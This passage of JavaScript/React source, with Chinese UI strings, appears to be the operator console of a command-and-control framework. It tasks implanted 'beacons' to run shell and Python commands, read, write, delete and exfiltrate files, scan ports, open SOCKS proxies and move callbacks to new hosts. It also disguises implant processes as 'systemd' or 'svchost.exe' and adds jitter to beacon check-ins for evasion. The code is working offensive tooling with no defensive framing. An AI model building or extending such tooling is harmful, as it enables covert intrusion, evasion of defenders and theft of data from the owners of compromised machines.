    if (quote === '`') {
      if (ch === '`') { quote = null; started = true } else { buf += ch }
      continue
    }
    if (escaped) { buf += ch; escaped = false; started = true; continue }
    if (ch === '\\' && quote !== "'") {
      const next = line[i + 1] || ''
      if (next && !/\s|["'`]/.test(next)) { buf += ch; started = true; continue }
      escaped = true; started = true; continue
    }
    if (quote) {
      if (ch === quote) { quote = null; started = true } else { buf += ch }
      continue
    }
    if (ch === "'" || ch === '"') { quote = ch; started = true; continue }
    if (ch === '`') { quote = '`'; started = true; continue }
    if (/\s/.test(ch)) {
      if (started) { tokens.push(buf); buf = ''; started = false }
      continue
    }
    buf += ch; started = true
  }
  if (escaped) buf += '\\'
  if (started) tokens.push(buf)
  const firstSpace = line.search(/\s/)
  let rawRest = firstSpace >= 0 ? line.slice(firstSpace + 1) : ''
  rawRest = rawRest.replace(/^\s*`([\s\S]*)`\s*$/, '$1')
  return { tokens, rawRest }
}

function commandArgs(cmdline, defaultPath) {
  const { tokens, rawRest } = parseCommandLine(cmdline)
  const cmd = tokens[0] || ''
  const rest = tokens.slice(1)
  const args = {}
  if (cmd === 'lexec' || cmd === 'wexec' || cmd === 'exec') {
    args.command = rawRest
    return { cmd, args }
  }
  if (cmd === 'python') {
    args.code = rawRest
    return { cmd, args }
  }
  if (cmd === 'tasks' || cmd === 'ltasks' || cmd === 'wtasks') {
    return { cmd, args }
  }
  if (['upgrade', 'lupgrade', 'wupgrade'].includes(cmd)) {
    for (let i = 0; i < rest.length; i++) {
      const token = rest[i]
      if (!token.startsWith('--')) continue
      const [rawKey, inline] = token.slice(2).split('=', 2)
      const key = ['url', 'host', 'port', 'protocol', 'key', 'token'].includes(rawKey) ? rawKey : ''
      if (!key) continue
      let value = inline
      if (value === undefined) value = rest[++i]
      if (value !== undefined) args[key] = key === 'port' ? Number(value) : value
    }
    return { cmd, args }
  }
  if (['masquerade', 'lmasquerade', 'wmasquerade', 'processhide', 'lprocesshide', 'wprocesshide'].includes(cmd)) {
    args.new_name = rawRest.trim()
    return { cmd, args }
  }
  if (cmd === 'fork' || cmd === 'lfork' || cmd === 'wfork') {
    return { cmd, args }
  }
  if (cmd === 'killbeacon' || cmd === 'lkillbeacon' || cmd === 'wkillbeacon') {
    return { cmd, args }
  }
  if (['settings', 'lsettings', 'wsettings'].includes(cmd)) {
    const flags = { min: 'fast_interval', fast: 'fast_interval', max: 'slow_interval', slow: 'slow_interval', current: 'current_interval', jitter: 'jitter', finish: 'finish_delay', aggregate: 'finish_delay', concurrency: 'max_concurrent_tasks', workers: 'max_concurrent_tasks' }
    for (let i = 0; i < rest.length; i++) {
      const token = rest[i]
      if (!token.startsWith('--')) continue
      const [rawKey, inline] = token.slice(2).split('=', 2)
      const key = flags[rawKey]
      if (!key) continue
      let value = inline
      if (value === undefined) {
        const candidate = rest[++i]
        if (candidate === undefined || candidate.startsWith('--')) { i -= 1; continue }
        value = candidate
      }
      const numeric = Number(value)
      if (Number.isFinite(numeric)) args[key] = numeric
    }
    return { cmd, args }
  }
  if (cmd === 'killtask' || cmd === 'lkilltask' || cmd === 'wkilltask') {
    args.task_id = rest[0] || ''
    return { cmd, args }
  }
  if (cmd === 'download' || cmd === 'ldownload' || cmd === 'wdownload') {
    args.path = rest[0] || ''
    return { cmd, args }
  }
  if (cmd === 'upload' || cmd === 'lupload' || cmd === 'wupload') {
    args.artifact_id = rest[0] || ''
    args.path = rest[1] || ''
    return { cmd, args }
  }
  if (['cd', 'ls', 'cat', 'pwd', 'mkdir', 'rm', 'tail', 'tee', 'dd', 'df', 'free', 'sysinfo', 'ps', 'netstat', 'whoami', 'env'].includes(cmd)) {
    const flags = rest.filter(token => token.startsWith('-'))
    const positional = rest.filter(token => !token.startsWith('-'))
    args.path = positional[0] || defaultPath
    if (cmd === 'tail') {
      const nIndex = rest.indexOf('-n')
      const nValue = nIndex >= 0 ? rest[nIndex + 1] : rest.find(token => /^-\d+$/.test(token))?.slice(1)
      args.lines = Number(nValue || 20)
      args.path = positional[positional.length - 1] || defaultPath
    }
    if (cmd === 'rm') args.recursive = flags.includes('-r') || flags.includes('-R') || flags.includes('--recursive')
    if (cmd === 'dd') { args.op = positional[0] || 'read'; if (positional[1]) args.offset = Number(positional[1]); if (positional[2]) args.length = Number(positional[2]) }
    return { cmd, args }
  }
  if (cmd === 'mv' || cmd === 'cp') {
    args.source = rest[0] || ''
    args.target = rest[1] || ''
    return { cmd, args }
  }
  if (['find', 'lfind', 'wfind'].includes(cmd)) {
    args.path = rest[0] || defaultPath
    args.pattern = rest[1] || '*'
    return { cmd, args }
  }
  if (['grep', 'lgrep', 'wgrep'].includes(cmd)) {
    const positional = rest.filter(token => !token.startsWith('-'))
    args.pattern = positional[0] || ''
    args.path = positional[1] || defaultPath
    args.ignore_case = rest.includes('-i')
    return { cmd, args }
  }
  if (cmd === 'ldf') { args.path = rest[0] || '/'; return { cmd, args } }
  if (cmd === 'lkill' || cmd === 'wkill') { args.pid = Number(rest[0] || 0); return { cmd, args } }
  if (cmd === 'ping') { args.host = rest[0] || ''; if (rest[1]) args.ports = rest[1].split(',').map(Number); return { cmd, args } }
  if (cmd === 'nmap') { args.host = rest[0] || ''; args.ports = rest[1] || '1-1024'; args.timeout = Number(rest[2] || 0.5); return { cmd, args } }
  if (rest.length) args.path = rest[0]
  return { cmd, args }
}

function autoTasksFromText(text) {
  return String(text || '').split('\n').map(line => line.trim()).filter(Boolean).map(line => {
    const parsed = commandArgs(line, '.')
    return { command: line, plugin: parsed.cmd, args: parsed.args }
  })
}

const COMMAND_HELP = {
  'cd': { args: 'path', placeholder: '/tmp' },
  'lls': { args: 'path', placeholder: '/tmp' },
  'lcat': { args: 'path', placeholder: '/etc/hosts' },
  'mkdir': { args: 'path', placeholder: '/tmp/newdir' },
  'rm': { args: 'path', placeholder: '/tmp/file' },
  'tail': { args: 'path lines', placeholder: '/var/log/syslog 50' },
  'ping': { args: 'host [ports]', placeholder: '10.0.0.1 80,443,22' },
  'nmap': { args: 'host [ports]', placeholder: '10.0.0.1 1-1024' },
  'luname': { args: '', placeholder: '' },
  'lps': { args: '', placeholder: '' },
  'lnetstat': { args: '', placeholder: '' },
  'wps': { args: '', placeholder: '' },
  'wnetstat': { args: '', placeholder: '' },
  'tasks': { args: '', placeholder: '' },
  'killtask': { args: 'task_id', placeholder: 'task_xxxxxxxxx' },
  'settings': { args: '--min --max --current --jitter --finish --concurrency', placeholder: '--max 30 --min 5' },
  'upgrade': { args: '--url|--host --port --protocol [--token] [--key]', placeholder: '--host 10.0.0.5 --port 9001 --protocol tcp' },
  'fork': { args: '', placeholder: '' },
  'killbeacon': { args: '', placeholder: '' },
  'processhide': { args: 'new_name', placeholder: 'systemd / svchost.exe' },
}

function blobToBase64(blob) {
  return new Promise((resolve, reject) => {
    const reader = new FileReader()
    reader.onload = () => {
      const result = String(reader.result || '')
      resolve(result.includes(',') ? result.split(',', 2)[1] : result)
    }
    reader.onerror = () => reject(reader.error || new Error('读取本地文件失败'))
    reader.readAsDataURL(blob)
  })
}

function normalizeTaskData(task) {
  return task?.result?.data || task?.data || {}
}

function formatTaskOutput(task) {
  const data = normalizeTaskData(task)
  if (Array.isArray(data.entries)) {
    const lines = [`${data.path || ''}  (${data.entries.length} entries)`]
    for (const entry of data.entries) {
      const type = entry.kind === 'dir' ? 'd' : entry.kind === 'error' ? '?' : '-'
      const mode = String(entry.mode || '----------')
      const modeText = mode.length >= 10 ? type + mode.slice(1) : type + '---------'
      const owner = entry.owner ?? entry.uid ?? '—'
      const group = entry.group ?? entry.gid ?? '—'
      lines.push(`${modeText} ${owner}:${group} ${String(entry.size ?? 0).padStart(10)} ${entry.mtime || ''} ${entry.name}`)
    }
    if (data.truncated) lines.push('[result truncated by plugin/source limit]')
    return lines.join('\n')
  }
  if (typeof data.text === 'string' && data.text) {
    return data.text + (data.truncated ? '\n[file content truncated by transport limit]' : '')
  }
  return task.output || task.error || JSON.stringify(task.result || {})
}


async function waitTask(taskId, onUpdate) {
  let current = null
  let lastStatus = ''
  for (let i = 0; i < 600; i++) {
    await new Promise(r => setTimeout(r, 500))
    current = await action('task.show', { task_id: taskId })
    if (current.status !== lastStatus) {
      lastStatus = current.status
      onUpdate?.(current)
    }
    if (['succeeded', 'failed', 'cancelled'].includes(current.status)) return current
  }
  return { ...(current || {}), timedOut: true }
}

async function runTaskAndWait(beaconId, plugin, args = {}, onUpdate) {
  const task = await action('task.create', { beacon_id: beaconId, plugin, args })
  onUpdate?.({ ...task, phase: 'created' })
  return waitTask(task.id, onUpdate)
}

function LineFilter({ entries, filter, setFilter, nextFilter, setNextFilter }) {
  const [pattern, setPattern] = useState('')
  const [mode, setMode] = useState('off')
  const [error, setError] = useState('')
  const apply = () => {
    setError('')
    if (!pattern.trim()) {
      setFilter({ pattern: '', mode: 'off', ids: [] })
      setNextFilter('')
      return
    }
    try { new RegExp(pattern, 'i') } catch (err) { setError(`正则无效：${err.message}`); return }
    if (mode === 'next') {
      setNextFilter(pattern)
      setFilter({ pattern: '', mode: 'off', ids: [] })
    } else if (mode === 'current') {
      setFilter({ pattern, mode: 'current', ids: entries.map(item => item.id) })
      setNextFilter('')
    } else if (mode === 'sticky') {
      setFilter({ pattern, mode: 'sticky', ids: [] })
      setNextFilter('')
    } else {
      setFilter({ pattern: '', mode: 'off', ids: [] })
      setNextFilter('')
    }
  }
  const clear = () => {
    setPattern(''); setMode('off'); setError('')
    setFilter({ pattern: '', mode: 'off', ids: [] }); setNextFilter('')
  }
  return <div className="filter-bar filter-bar-rich">
    <input placeholder="正则，例如 error|timeout|README" value={pattern} onChange={e => setPattern(e.target.value)} onKeyDown={e => e.key === 'Enter' && apply()} />
    <select value={mode} onChange={e => setMode(e.target.value)}>
      <option value="off">关闭筛选</option>
      <option value="current">筛选当前屏幕</option>
      <option value="next">筛选下一条结果</option>
      <option value="sticky">持续筛选</option>
    </select>
    <button className="primary" onClick={apply}>应用</button>
    <button className="ghost" onClick={clear}>清除</button>
    {nextFilter && <span className="micro filter-active">NEXT: {nextFilter}</span>}
    {filter.mode !== 'off' && <span className="micro filter-active">ACTIVE: {filter.mode} / {filter.pattern}</span>}
    {error && <span className="filter-error">{error}</span>}
  </div>
}

function filterText(text, pattern) {
  if (!pattern) return text
  try {
    const re = new RegExp(pattern, 'i')
    return text.split('\n').filter(line => re.test(line)).join('\n')
  } catch { return text }
}

function shellQuote(value) {
  return `'${String(value ?? '').replace(/'/g, "'\\''")}'`
}

function BeaconConsole({ beacon, plugins, listeners, onBack }) {
  const [tab, setTab] = useState('terminal')
  const [beaconInfo, setBeaconInfo] = useState(beacon)
  const [beaconSettings, setBeaconSettings] = useState({ fast_interval: 5, slow_interval: 30, finish_delay: 5, jitter: 0.2, max_concurrent_tasks: 8, current_interval: 5 })
  const [settingsDirty, setSettingsDirty] = useState(false)
  const [settingsMsg, setSettingsMsg] = useState('')
  const [beaconNote, setBeaconNote] = useState('')
  const [noteDirty, setNoteDirty] = useState(false)
  const [noteMsg, setNoteMsg] = useState('')
  const [upgradeForm, setUpgradeForm] = useState({ protocol: 'tcp', target: '', port: '', token: '', key: '' })
  const [protocolMsg, setProtocolMsg] = useState('')
  const [path, setPath] = useState('.')
  const [entries, setEntries] = useState([])
  const [fileChildren, setFileChildren] = useState({})
  const [expandedDirs, setExpandedDirs] = useState({})
  const [selectedFile, setSelectedFile] = useState(null)
  const [fileEdit, setFileEdit] = useState('')
  const [fileMode, setFileMode] = useState('view')
  const [fileMsg, setFileMsg] = useState('')
  const [createFileOpen, setCreateFileOpen] = useState(false)
  const [createFileDir, setCreateFileDir] = useState('.')
  const [createFileName, setCreateFileName] = useState('')
  const [createFileContent, setCreateFileContent] = useState('')
  const [createFileBusy, setCreateFileBusy] = useState(false)
  const [deleteFileOpen, setDeleteFileOpen] = useState(false)
  const [deleteFileBusy, setDeleteFileBusy] = useState(false)
  const [outputs, setOutputs] = useState([])
  const [taskHistory, setTaskHistory] = useState([])
  const [queueMsg, setQueueMsg] = useState('')
  const [stopBusy, setStopBusy] = useState(false)
  const [input, setInput] = useState('')
  const [history, setHistory] = useState([])
  const [historyEntries, setHistoryEntries] = useState([])
  const [historyIndex, setHistoryIndex] = useState(-1)
  const [showSuggest, setShowSuggest] = useState(false)
  const [filter, setFilter] = useState({ pattern: '', mode: 'off' })
  const [nextFilter, setNextFilter] = useState('')
  const [busy, setBusy] = useState(false)
  const terminalRef = useRef(null)
  const terminalScrollRef = useRef({ top: 0, follow: true })
  const [parallelTaskCount, setParallelTaskCount] = useState(0)
  const [pyName, setPyName] = useState('script')
  const [pyScript, setPyScript] = useState("import os\n\nprint('hello from', os.getcwd())\n")
  const [templates, setTemplates] = useState([])
  const [templateName, setTemplateName] = useState('')
  const [templateMsg, setTemplateMsg] = useState('')
  const [quickModule, setQuickModule] = useState('system')
  const [quickParams, setQuickParams] = useState({ path: '', pattern: '*', lines: 20, host: '127.0.0.1', ports: '1-1024', command: 'id', proxyPort: 1080 })
  const [quickDialog, setQuickDialog] = useState(null)
  const [quickSearch, setQuickSearch] = useState('')
  const [quickValues, setQuickValues] = useState({})
  const pluginNames = useMemo(() => {
    const prefix = beacon.platform === 'windows' ? 'w' : 'l'
    const base = plugins.filter(p => p.kind === 'implant' && p.platform === beacon.platform).flatMap(p => p.commands?.length ? p.commands : [p.name]).map(name => name.startsWith(prefix) && name.length > 1 ? name.slice(1) : name)
    return [...new Set(['proxy start', 'proxy stop', 'proxy info', 'socks start', 'socks stop', 'socks info', ...base])]
  }, [plugins, beacon.platform])
  const suggestions = pluginNames.filter(name => name.toLowerCase().startsWith(input.split(' ')[0].toLowerCase())).slice(0, 10)

  const localFetch = async (url, options = {}) => {
    const res = await fetch(url, { ...options, headers: { 'X-Client-Key': sessionStorage.getItem('pyexec_token') || '', ...(options.headers || {}) } })
    return res.json()
  }
  const loadHistory = useCallback(async () => {
    const data = await localFetch('/api/local/history?limit=300')
    const items = data.items || []
    setHistoryEntries(items)
    setHistory(items.map(item => item.command))
  }, [])
  const loadTaskHistory = useCallback(async () => {
    try {
      const tasks = await action('task.list', { beacon_id: beacon.id, limit: 1000 })
      setTaskHistory((tasks || []).slice(0, 200).reverse())
    } catch { /* transient refresh errors are shown by the main app */ }
  }, [beacon.id])
  useEffect(() => {
    loadTaskHistory()
    const id = setInterval(loadTaskHistory, 4000)
    return () => clearInterval(id)
  }, [loadTaskHistory])
  const recordHistory = async (command, kind = 'command') => {
    await localFetch('/api/local/history', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ command, kind, beacon_id: beacon.id, beacon_host: beacon.hostname }),
    })
    await loadHistory()
  }
  const loadTemplates = useCallback(async () => {
    const data = await localFetch('/api/local/templates')
    setTemplates(data.items || [])
  }, [])
  useEffect(() => { loadHistory(); loadTemplates() }, [loadHistory, loadTemplates])

  const loadBeaconInfo = useCallback(async () => {
    try {
      const info = await action('beacon.show', { beacon_id: beacon.id })
      setBeaconInfo(info)
      if (!noteDirty) setBeaconNote(info.note || '')
      if (!settingsDirty) {
        const s = info.settings || {}
        setBeaconSettings({
          fast_interval: s.fast_interval ?? info.heartbeat_fast ?? 5,
          slow_interval: s.slow_interval ?? info.heartbeat_slow ?? 30,
          finish_delay: s.finish_delay ?? info.result_finish_delay ?? 5,
          jitter: s.jitter ?? info.heartbeat_jitter ?? 0.2,
          max_concurrent_tasks: s.max_concurrent_tasks ?? info.max_concurrent_tasks ?? 8,
          current_interval: info.heartbeat_interval ?? s.current_interval ?? 5,
        })
      }
    } catch (err) { setSettingsMsg(err.message) }
  }, [beacon.id, settingsDirty, noteDirty])
  useEffect(() => { loadBeaconInfo(); const id = setInterval(loadBeaconInfo, 5000); return () => clearInterval(id) }, [loadBeaconInfo])
  const updateBeaconSetting = (key, value) => {
    setSettingsDirty(true)
    setBeaconSettings(prev => ({ ...prev, [key]: value }))
  }
  const saveBeaconSettings = async () => {
    setSettingsMsg('')
    try {
      const out = await action('beacon.settings', { beacon_id: beacon.id, settings: {
        fast_interval: Number(beaconSettings.fast_interval),
        slow_interval: Number(beaconSettings.slow_interval),
        finish_delay: Number(beaconSettings.finish_delay),
        jitter: Number(beaconSettings.jitter),
        max_concurrent_tasks: Number(beaconSettings.max_concurrent_tasks),
        current_interval: Number(beaconSettings.current_interval),
      } })
      setSettingsDirty(false)
      setSettingsMsg(out?.task ? `设置任务已下发：${out.task.id}` : '设置已下发')
      await loadBeaconInfo()
    } catch (err) { setSettingsMsg(err.message) }
  }

  const saveBeaconNote = async () => {
    setNoteMsg('')
    try {
      const saved = await action('beacon.note', { beacon_id: beacon.id, note: beaconNote })
      setNoteDirty(false)
      setNoteMsg(`备注已保存 · ${saved.note_updated_at || ''}`)
      await loadBeaconInfo()
    } catch (err) { setNoteMsg(err.message) }
  }


  const upgradeProtocol = async () => {
    const target = String(upgradeForm.target || '').trim()
    if (!target) { setProtocolMsg('请输入目标 IP 或 URL'); return }
    setProtocolMsg('')
    try {
      const args = { protocol: upgradeForm.protocol }
      if (target.includes('://')) args.url = target
      else args.host = target
      if (String(upgradeForm.port || '').trim()) args.port = Number(upgradeForm.port)
      if (String(upgradeForm.token || '').trim()) args.token = upgradeForm.token.trim()
      if (String(upgradeForm.key || '').trim()) args.key = upgradeForm.key.trim()
      const task = await action('task.create', { beacon_id: beacon.id, plugin: 'upgrade', args })
      setProtocolMsg(`协议升级任务已下发：${task.id} · ${upgradeForm.protocol} · ${target}${args.port ? `:${args.port}` : ''}`)
      await loadBeaconInfo()
    } catch (err) { setProtocolMsg(err.message) }
  }

  const loadDir = useCallback(async (target = path) => {
    setBusy(true); setFileMsg('')
    try {
      const taskRecord = await action('file.list', { beacon_id: beacon.id, path: target })
      setFileMsg(`任务已下发 · ${taskRecord.id} · 等待 Beacon 领取…`)
      const task = await waitTask(taskRecord.id, state => {
        if (state.status === 'dispatched') setFileMsg(`Beacon 已获取任务 · 正在读取目录…`)
      })
      if (task.timedOut) { setFileMsg(`等待超时 · 当前状态：${task.status || 'unknown'} · 请检查 Beacon 是否在线`)
      } else {
        const data = normalizeTaskData(task)
        if (data.entries) { setEntries(data.entries); setFileChildren({}); setExpandedDirs({}); setPath(data.path || target); setFileMsg(data.truncated ? '目录已读取 · Beacon 已获取任务 · 结果按传输限制截断' : '目录已读取 · Beacon 已获取任务') }
        else setFileMsg(task.output || task.error || '目录读取失败')
      }
    } catch (err) { setFileMsg(err.message) } finally { setBusy(false) }
  }, [beacon.id, path])
  useEffect(() => { if (tab === 'files' && !entries.length) loadDir('.') }, [tab])

  const loadChildDir = async (target) => {
    try {
      const taskRecord = await action('file.list', { beacon_id: beacon.id, path: target })
      const task = await waitTask(taskRecord.id, state => {
        if (state.status === 'dispatched') setFileMsg(`Beacon 已获取任务 · 正在展开 ${target}…`)
      })
      if (task.timedOut) throw new Error(`展开目录等待超时：${taskRecord.id}`)
      const data = normalizeTaskData(task)
      if (!data.entries) throw new Error(task.output || task.error || '目录读取失败')
      setFileChildren(prev => ({ ...prev, [target]: data.entries }))
    } catch (err) { setFileMsg(err.message) }
  }

  const toggleDir = async (entry) => {
    const target = entry.path
    if (expandedDirs[target]) {
      setExpandedDirs(prev => { const next = { ...prev }; delete next[target]; return next })
      return
    }
    setExpandedDirs(prev => ({ ...prev, [target]: true }))
    if (!fileChildren[target]) await loadChildDir(target)
  }

  const openFile = async (entry) => {
    if (entry.kind === 'dir') { await toggleDir(entry); return }
    setBusy(true); setFileMsg('')
    try {
      const taskRecord = await action('file.read', { beacon_id: beacon.id, path: entry.path, length: 4 * 1024 * 1024 })
      setFileMsg(`任务已下发 · ${taskRecord.id} · 等待 Beacon 领取…`)
      const task = await waitTask(taskRecord.id, state => {
        if (state.status === 'dispatched') setFileMsg('Beacon 已获取任务 · 正在读取文件…')
      })
      if (task.timedOut) { setFileMsg(`等待超时 · 当前状态：${task.status || 'unknown'} · 请检查 Beacon 是否在线`)
      } else {
        const data = normalizeTaskData(task)
        setSelectedFile({ path: entry.path, name: entry.name, text: data.text || task.output || '', binary: !!data.binary, content_b64: data.content_b64 || '', truncated: !!data.truncated })
        setFileEdit(data.text || '')
        setFileMode('view')
        setFileMsg(data.truncated ? '文件已读取 · Beacon 已获取任务 · 内容已截断' : '文件已读取 · Beacon 已获取任务')
      }
    } catch (err) { setFileMsg(err.message) } finally { setBusy(false) }
  }
  const saveSelectedFile = async () => {
    if (!selectedFile?.path || selectedFile.binary) return
    setBusy(true); setFileMsg('')
    try {
      const taskRecord = await action('file.write', { beacon_id: beacon.id, path: selectedFile.path, content: fileEdit })
      setFileMsg(`任务已下发 · ${taskRecord.id} · 等待 Beacon 领取…`)
      const task = await waitTask(taskRecord.id, state => {
        if (state.status === 'dispatched') setFileMsg('Beacon 已获取任务 · 正在写入文件…')
      })
      if (task.timedOut) setFileMsg(`等待超时 · 当前状态：${task.status || 'unknown'} · 请检查 Beacon 是否在线`)
      else {
        setSelectedFile(prev => ({ ...prev, text: fileEdit }))
        setFileMsg(`已保存 ${selectedFile.path} · ${task.output || task.status}`)
        await loadDir(path)
      }
    } catch (err) { setFileMsg(err.message) } finally { setBusy(false) }
  }
  const openCreateFile = () => {
    setCreateFileDir(path || '.')
    setCreateFileName('')
    setCreateFileContent('')
    setCreateFileBusy(false)
    setCreateFileOpen(true)
  }
  const createTargetFile = async () => {
    const name = createFileName.trim()
    if (!name) { setFileMsg('请输入文件名'); return }
    const dir = (createFileDir.trim() || '.').replace(/\/+$/, '')
    const targetPath = dir === '/' ? `/${name.replace(/^\/+/, '')}` : `${dir}/${name.replace(/^\/+/, '')}`
    setCreateFileBusy(true); setFileMsg('')
    try {
      const taskRecord = await action('file.write', { beacon_id: beacon.id, path: targetPath, content: createFileContent, mode: 'overwrite' })
      const task = await waitTask(taskRecord.id, state => {
        if (state.status === 'dispatched') setFileMsg(`Beacon 已获取任务 · 正在创建 ${targetPath}`)
      })
      if (task.timedOut) throw new Error(`创建文件等待超时：${taskRecord.id}`)
      if (task.status !== 'succeeded') throw new Error(task.error || `创建文件失败：${task.status || 'unknown'}`)
      setCreateFileOpen(false)
      setSelectedFile({ path: targetPath, name, text: createFileContent, binary: false, content_b64: '', truncated: false })
      setFileEdit(createFileContent)
      setFileMode('view')
      setPath(dir || '.')
      await loadDir(dir || '.')
      setFileMsg(`文件已创建：${targetPath}`)
    } catch (err) { setFileMsg(err.message) } finally { setCreateFileBusy(false) }
  }
  const openDeleteFile = () => {
    if (!selectedFile?.path) { setFileMsg('请先选择要删除的文件'); return }
    setDeleteFileOpen(true)
  }
  const deleteSelectedFile = async () => {
    if (!selectedFile?.path) return
    const target = selectedFile
    setDeleteFileBusy(true); setFileMsg('')
    try {
      const taskRecord = await action('task.create', { beacon_id: beacon.id, plugin: 'rm', args: { path: target.path, recursive: false } })
      const task = await waitTask(taskRecord.id, state => {
        if (state.status === 'dispatched') setFileMsg(`Beacon 正在删除：${target.path}`)
      })
      if (task.timedOut) throw new Error(`删除等待超时：${taskRecord.id}`)
      if (task.status !== 'succeeded') throw new Error(task.error || `删除失败：${task.status || 'unknown'}`)
      setDeleteFileOpen(false)
      setSelectedFile(null)
      setFileEdit('')
      setFileMode('view')
      await loadDir(path)
      setFileMsg(`已删除：${target.path}`)
    } catch (err) { setFileMsg(err.message) } finally { setDeleteFileBusy(false) }
  }
  const uploadToTarget = async (upload) => {
    if (!upload) return
    setBusy(true); setFileMsg(`上传 ${upload.name} …`)
    const targetPath = `${path}/${upload.name}`.replace(/\/+/g, '/')
    const chunkSize = 8 * 1024
    try {
      let offset = 0
      do {
        const chunk = upload.slice(offset, offset + chunkSize)
        const content_b64 = await blobToBase64(chunk)
        const result = await action('file.upload_chunk', {
          beacon_id: beacon.id, path: targetPath, offset,
          mode: offset === 0 ? 'start' : 'append', content_b64,
        })
        const task = await waitTask(result.task.id, state => {
          if (state.status === 'dispatched') setFileMsg(`上传 ${upload.name}: Beacon 正在写入 ${offset + chunk.size}/${upload.size} B`)
        })
        if (task.timedOut) throw new Error(`上传分块等待超时：${result.task.id}`)
        if (task.status !== 'succeeded') throw new Error(task.error || `上传分块失败：${task.status || 'unknown'}`)
        offset += chunk.size
        setFileMsg(`上传 ${upload.name}: ${offset}/${upload.size} B`)
      } while (offset < upload.size)
      await loadDir(path)
      setFileMsg(`上传完成：${targetPath} (${upload.size} B)`)
    } catch (err) { setFileMsg(err.message) } finally { setBusy(false) }
  }
  const downloadSelected = async () => {
    if (!selectedFile?.path) return
    setBusy(true); setFileMsg(`下载 ${selectedFile.path} …`)
    try {
      const chunks = []
      let offset = 0
      let chunkCount = 0
      while (true) {
        if (++chunkCount > 4096) throw new Error('下载分块超过上限，已中止')
        const taskRecord = await action('file.download', { beacon_id: beacon.id, path: selectedFile.path, offset, length: 1024 * 1024 })
        const task = await waitTask(taskRecord.id)
        if (task.timedOut) throw new Error('下载任务等待超时')
        const data = normalizeTaskData(task)
        if (data.content_b64) {
          const raw = atob(data.content_b64)
          const bytes = new Uint8Array(raw.length)
          for (let i = 0; i < raw.length; i++) bytes[i] = raw.charCodeAt(i)
          chunks.push(bytes)
        }
        const advanced = Number(data.length || 0)
        if (!advanced && !data.eof) throw new Error('服务端返回 0 字节但未到达文件末尾，已中止下载')
        offset += advanced
        setFileMsg(`下载 ${selectedFile.path}: ${offset} B`)
        if (data.eof || !advanced) break
      }
      const blob = new Blob(chunks, { type: 'application/octet-stream' })
      const url = URL.createObjectURL(blob)
      const a = document.createElement('a')
      a.href = url; a.download = selectedFile.name || 'download.bin'; a.click()
      URL.revokeObjectURL(url)
      setFileMsg(`下载完成：${selectedFile.path} (${offset} B)`)
    } catch (err) { setFileMsg(err.message) } finally { setBusy(false) }
  }

  const displayOutput = (entry) => {
    const pattern = entry.localFilter || (filter.mode === 'sticky' ? filter.pattern : filter.mode === 'current' && filter.ids?.includes(entry.id) ? filter.pattern : '')
    if (!pattern) return entry.output
    const filtered = filterText(entry.output, pattern)
    return filtered || '[无匹配行]'
  }
  const addOutput = (entry) => {
    setOutputs(prev => [...prev, nextFilter ? { ...entry, localFilter: nextFilter } : entry])
    if (nextFilter) setNextFilter('')
  }
  const updateOutput = (id, output) => setOutputs(prev => prev.map(item => item.id === id ? { ...item, output } : item))
  const updateOutputTaskId = (id, taskId) => setOutputs(prev => prev.map(item => item.id === id ? { ...item, taskId } : item))
  const updateTaskStatus = (id, status) => setOutputs(prev => prev.map(item => {
    if (item.id !== id) return item
    const parts = item.status ? item.status.split(' → ') : []
    return parts.includes(status) ? item : { ...item, status: [...parts, status].join(' → ') }
  }))

  const trackCommandTask = async (entryId, taskRecord) => {
    const taskId = taskRecord?.id || taskRecord?.task_id || ''
    setParallelTaskCount(count => count + 1)
    updateOutputTaskId(entryId, taskId)
    updateTaskStatus(entryId, `已下发 · ${taskId}`)
    updateOutput(entryId, '等待 Beacon 回连领取任务…')
    try {
      const done = await waitTask(taskId, state => {
        if (state.status === 'dispatched') {
          updateTaskStatus(entryId, `Beacon 已获取 · ${taskId}`)
          updateOutput(entryId, 'Beacon 正在执行…')
        } else if (state.status === 'queued') {
          updateTaskStatus(entryId, `排队中 · ${taskId}`)
        }
      })
      if (done.timedOut) {
        updateTaskStatus(entryId, `等待超时 · ${done.status || 'unknown'}`)
        updateOutput(entryId, 'Beacon 未领取任务，请检查 Beacon 是否在线或回连间隔。')
      } else if (done.status === 'succeeded') {
        updateTaskStatus(entryId, `执行完成 · ${done.status}`)
        updateOutput(entryId, formatTaskOutput(done))
      } else {
        updateTaskStatus(entryId, `执行${done.status === 'cancelled' ? '取消' : '失败'} · ${done.status || 'unknown'}`)
        updateOutput(entryId, done.error || formatTaskOutput(done))
      }
    } catch (err) {
      updateTaskStatus(entryId, '轮询失败')
      updateOutput(entryId, err.message)
    } finally {
      setParallelTaskCount(count => Math.max(0, count - 1))
    }
  }

  const runCommand = async (raw = input) => {
    const cmdline = String(raw || '').trim()
    if (!cmdline) return
    const parsed = commandArgs(cmdline, path)
    const cmd = parsed.cmd
    const args = parsed.args
    const entryId = crypto.randomUUID ? `local-${crypto.randomUUID()}` : `local-${Date.now()}-${Math.random().toString(16).slice(2)}`
    const entry = { id: entryId, cmd: cmdline, output: '正在创建任务…', status: '' }
    addOutput(entry); setInput(''); setShowSuggest(false)
    await recordHistory(cmdline, 'command')
    if (cmd === 'download' || cmd === 'ldownload' || cmd === 'wdownload' || cmd === 'upload' || cmd === 'lupload' || cmd === 'wupload') {
      setBusy(true)
      try {
        let result
        if (cmd === 'download' || cmd === 'ldownload' || cmd === 'wdownload') {
          if (!args.path) throw new Error('用法：download <目标文件路径>')
          result = await action('file.collect', { beacon_id: beacon.id, path: args.path })
          updateOutput(entry.id, `文件收集任务已创建：${result.task?.id || ''}\nTicket: ${result.ticket?.ticket_id || ''}\n文件会先保存到服务端文件管理。`)
          if (result.task) void trackCommandTask(entry.id, result.task)
        } else {
          if (!args.artifact_id || !args.path) throw new Error('用法：upload <artifact_id> <目标路径>')
          result = await action('file.push', { beacon_id: beacon.id, artifact_id: args.artifact_id, path: args.path })
          updateOutput(entry.id, `文件下发任务已创建：${result.task?.id || ''}\nTicket: ${result.ticket?.ticket_id || ''}\n目标路径：${args.path}`)
          if (result.task) void trackCommandTask(entry.id, result.task)
        }
      } catch (err) { updateOutput(entry.id, err.message); updateTaskStatus(entry.id, '下发失败') } finally { setBusy(false) }
      return
    }
    if (cmd === 'proxy' || cmd === 'socks') {
      setBusy(true)
      try {
        const tokens = parseCommandLine(cmdline).tokens
        const sub = String(tokens[1] || 'info').toLowerCase()
        let data
        if (sub === 'start') data = await action('proxy.start', { beacon_id: beacon.id, port: Number(tokens[2] || 1080), username: tokens[3] || '', password: tokens[4] || '' })
